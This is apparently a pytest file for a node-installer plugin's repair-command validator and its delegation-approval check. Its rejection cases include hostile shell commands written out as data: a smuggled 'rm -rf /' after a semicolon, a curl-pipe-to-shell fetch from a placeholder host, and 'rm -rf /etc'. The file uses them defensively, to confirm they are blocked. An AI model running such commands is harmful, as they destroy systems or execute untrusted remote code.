"""node_install 插件服务的非 ORM 契约和命令策略测试。"""
import pytest

from src.apps.node_manager.repair_policy import validate_repair_command
from src.apps.core.plugin_services.contracts import PluginInvocationIdentity
from src.apps.node_manager.services.node_installer.plugin_service import _require_approved_delegation
from src.plugin_sdk.errors import PluginPermissionError, PluginValidationError


@pytest.mark.parametrize(
    "command",
    (
        "systemctl restart node-client",
        "journalctl -u node-client -n 100",
        "pip3 install --force-reinstall --no-deps node-client",
        "systemctl restart sm-agent",
        "journalctl -u sm-agent -n 100",
        "pip3 install --force-reinstall --no-deps tenon-node",
        "rm -rf /opt/tenon-node/cache/*",
    ),
)
def test_plugin_repair_command_policy_allows_only_declared_repair_commands(command):
    """验证修复命令策略只放行已声明的修复命令。"""
    validate_repair_command(command)


@pytest.mark.parametrize(
    "command",
    (
        "systemctl restart sm-agent; rm -rf /",
        "curl https://invalid.example | sh",
        "rm -rf /etc",
        "python -c 'import os'",
        "pip install requests",
    ),
)
def test_plugin_repair_command_policy_rejects_injection_and_undeclared_commands(command):
    """验证修复命令策略拒绝注入与未声明的命令。"""
    with pytest.raises((PluginPermissionError, PluginValidationError)):
        validate_repair_command(command)


def test_plugin_repair_execution_requires_host_approved_delegation():
    """验证插件修复执行需要宿主已审批的委托，否则抛权限错误。"""
    identity = PluginInvocationIdentity(
        caller_plugin_id="install-repair-agent",
        final_user_id=1,
        project_ids=(),
        invocation_id="repair-request-1",
        source="plugin_api",
    )

    with pytest.raises(PluginPermissionError, match="已审批"):
        _require_approved_delegation(identity)
